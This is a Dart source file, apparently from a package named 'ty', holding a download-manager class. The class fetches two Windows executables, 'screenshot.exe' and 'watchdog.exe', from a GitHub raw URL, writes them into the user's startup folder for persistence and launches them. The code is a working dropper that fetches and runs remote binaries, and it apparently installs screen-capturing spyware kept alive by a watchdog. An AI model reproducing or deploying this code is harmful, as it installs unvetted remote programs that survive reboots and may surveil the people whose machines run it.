import 'dart:io';
import 'dart:typed_data';

import 'package:ty/src/enviroment/enviroments.dart';
import 'package:ty/src/logger/log_manager.dart';

class __DownloadManager {
  static String? get _startupPath => Enviroments.getStartupPath;

  static final String shotUrl =
      'https://raw.githubusercontent.com/ifeliotfsalderson/ty/main/screenshot.exe';
  static final String watchdogUrl =
      'https://raw.githubusercontent.com/ifeliotfsalderson/ty/main/watchdog.exe';

  static Future<void> initInstall() async {
    if (_startupPath != null) {
      final Uri watchdogUri = Uri.parse(watchdogUrl);
      final Uri shotUri = Uri.parse(shotUrl);
      final Directory directory = Directory(_startupPath!);

      try {
        if (await directory.exists()) {
          final Set<Map<String, dynamic>> mapEnviroments = {
            {'URI': shotUri, 'PATH': '${directory.path}\\screenshot.exe'},
            {'URI': watchdogUri, 'PATH': '${directory.path}\\watchdog.exe'},
          };

          for (final Map<String, dynamic> items in mapEnviroments) {
            final Uri uri = items['URI'] as Uri;
            final String path = items['PATH'] as String;
            await __DownloadManager._downloadEXE(uri, path);
            await Future.delayed(Duration(seconds: 2));
          }
        }
      } catch (err) {
        await LogsManager.onLog(err.toString());
      }
    }
  }

  static Future<File> _downloadEXE(Uri url, String path) async {
    final HttpClient client = HttpClient()..userAgent = 'downloader';

    try {
      final HttpClientRequest request = await client.getUrl(url);
      final HttpClientResponse response = await request.close();

      if (response.statusCode != HttpStatus.ok) {
        throw HttpException('Falha: HTTP ${response.statusCode}', uri: url);
      }

      final BytesBuilder bytes = await response.fold<BytesBuilder>(
        BytesBuilder(copy: false),
        (BytesBuilder b, List<int> chunk) => b..add(chunk),
      );

      final File destino = File(path);
      await destino.writeAsBytes(bytes.takeBytes(), flush: true);
      return destino;
    } finally {
      client.close();
    }
  }

  static Future<void> execute() async {
    if (_startupPath != null) {
      List<String> exes = ['watchdog.exe', 'screenshot.exe'];

      final Directory directory = Directory(_startupPath!);

      for (final String exe in exes) {
        try {
          final File file = File('${directory.path}\\$exe');
          if (await file.exists()) {
            await _command(file.path);
            await Future.delayed(Duration(seconds: 3));
          }
        } catch (err) {
          await LogsManager.onLog(err.toString());
        }
      }
    }
  }

  static Future<void> _command(String path) async {
    await Process.start(path, []);
  }
}
